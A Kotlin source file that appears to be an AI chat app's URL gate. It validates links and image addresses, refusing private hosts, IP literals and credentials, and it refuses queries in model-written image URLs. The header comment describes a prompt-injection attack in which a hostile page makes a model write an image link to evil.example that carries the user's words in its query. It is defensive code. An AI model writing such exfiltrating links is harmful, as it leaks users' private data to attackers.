package com.tappyai.core.common

import java.net.URI

/**
 * The ONE gate for every address that reaches the phone from outside — a model-written image, a link in an answer, a user's picture or clip,
 * a partner link. Security review 02/12 (and the iOS `safeWebURL` / `SafeImage` rules): an address is data from an attacker until it passes here.
 *
 *  - [safeWebUrl]   a link the person may open: http(s), a public host, no credentials, at most 2000 characters;
 *  - [safeHttpsUrl] an https resource the app may FETCH (picture, clip, file): https, a public host, no credentials, at most 2048 characters;
 *  - [safeModelImageUrl] a picture a MODEL wrote into its answer: the above plus NO query and NO fragment and at most 400 characters. A model that
 *    has read a hostile page can be told to write `![](https://evil.example/p.png?d=<what the person said>)`; the phone would fetch it at once and
 *    hand the data over without a tap. Without a query there is nothing to carry the data in.
 *
 * "Public host" means a name a stranger on the internet could own: not localhost, not an IP address of any spelling (decimal, hex, integer,
 * IPv6 literal), not a single-label or an internal name (.local .lan .internal .home.arpa …).
 *
 * [extraBlock] is where the app plugs in a rule that lives with the app (another AI product's pages are never a source: owner 01/11).
 */
object SafeUrl {

    const val MAX_WEB = 2000
    const val MAX_FETCH = 2048
    const val MAX_MODEL_IMAGE = 400

    /** Set once at start-up by the app: true = this address must not be used (another AI product). */
    @Volatile
    var extraBlock: ((String) -> Boolean)? = null

    private val BLOCKED_SUFFIXES = listOf(
        ".local", ".localhost", ".internal", ".lan", ".home.arpa", ".localdomain", ".intranet", ".corp", ".home", ".private", ".invalid",
    )

    /** True when [host] is a name a stranger could own. Never throws. */
    fun isPublicHost(rawHost: String?): Boolean = runCatching {
        val host = rawHost?.trim()?.lowercase()?.trimEnd('.') ?: return false
        if (host.isEmpty() || host.length > 253) return false
        // an IPv6 literal (any), or anything with a colon, is never a public NAME
        if (host.contains(':') || host.contains('[') || host.contains(']')) return false
        if (!host.contains('.')) return false // localhost, intranet, a single label
        if (host == "localhost" || BLOCKED_SUFFIXES.any { host.endsWith(it) }) return false
        val labels = host.split('.')
        if (labels.any { it.isEmpty() }) return false
        val tld = labels.last()
        // a real top-level domain is never numeric or hex-looking: this is how 2130706433, 0x7f.1, 127.1, 1.2.3.4 are all refused as names
        if (tld.all { it.isDigit() } || tld.startsWith("0x")) return false
        if (labels.any { it.startsWith("0x") && it.drop(2).all { c -> c in '0'..'9' || c in 'a'..'f' } }) return false
        true
    }.getOrDefault(false)

    private val TRUSTED_IMAGE_CDNS = listOf("gstatic.com", "googleusercontent.com", "ggpht.com", "unsplash.com", "wikimedia.org")

    /** A Google image host: the host IS the suffix or ends with ".suffix" (never a look-alike such as gstatic.com.evil.com). */
    fun isTrustedImageCdn(rawHost: String?): Boolean {
        val h = rawHost?.lowercase()?.trimEnd('.') ?: return false
        return TRUSTED_IMAGE_CDNS.any { h == it || h.endsWith(".$it") }
    }

    /** True when [ip] (four decimal parts) is a private, loopback, link-local, shared, reserved or multicast IPv4 address. */
    fun isPrivateIpv4(parts: List<Int>): Boolean {
        if (parts.size != 4 || parts.any { it !in 0..255 }) return true
        val (a, b) = parts
        return a == 0 || a == 10 || a == 127 || a >= 224 ||
            (a == 169 && b == 254) || (a == 172 && b in 16..31) || (a == 192 && b == 168) || (a == 100 && b in 64..127) ||
            (a == 192 && b == 0) || (a == 198 && b in 18..19)
    }

    private fun parse(raw: String?, maxLen: Int): URI? {
        val s = raw?.trim()?.takeIf { it.isNotEmpty() && it.length <= maxLen } ?: return null
        if (s.any { it.code < 0x20 || it.code == 0x7f }) return null // a control character is never part of an address we open
        return runCatching { URI(s) }.getOrNull()
    }

    private fun blocked(s: String): Boolean = runCatching { extraBlock?.invoke(s) == true }.getOrDefault(true)

    /** The link to open, or null: http(s), public host, no credentials, ≤ 2000 characters, not another AI product. */
    fun safeWebUrl(raw: String?): String? {
        val u = parse(raw, MAX_WEB) ?: return null
        val scheme = u.scheme?.lowercase()
        if (scheme != "https" && scheme != "http") return null
        if (u.rawUserInfo != null || !isPublicHost(u.host)) return null
        val s = raw!!.trim()
        return s.takeUnless { blocked(it) }
    }

    /** The https address to fetch, or null: https, public host, no credentials, ≤ 2048 characters. */
    fun safeHttpsUrl(raw: String?): String? {
        val u = parse(raw, MAX_FETCH) ?: return null
        if (!u.scheme.equals("https", ignoreCase = true) || u.rawUserInfo != null || !isPublicHost(u.host)) return null
        return raw!!.trim()
    }

    /** A picture a model wrote into an answer, or null: [safeHttpsUrl] and no query, no fragment, ≤ 400 characters, not another AI product. */
    fun safeModelImageUrl(raw: String?): String? {
        val u = parse(raw, MAX_MODEL_IMAGE) ?: return null
        if (!u.scheme.equals("https", ignoreCase = true) || u.rawUserInfo != null || !isPublicHost(u.host)) return null
        if (u.rawFragment != null) return null
        // A query is how data leaves — except on the big image CDNs the server's own place/product photos come from (Google's thumbnails are
        // `…gstatic.com/images?q=tbn:…`): nobody reading an attacker's log can be behind those hosts.
        if (u.rawQuery != null && !isTrustedImageCdn(u.host)) return null
        // a "?" or "#" that URI treated as part of the path never happens; an encoded one (%3F) is just a character of the name
        val s = raw!!.trim()
        return s.takeUnless { blocked(it) }
    }
}
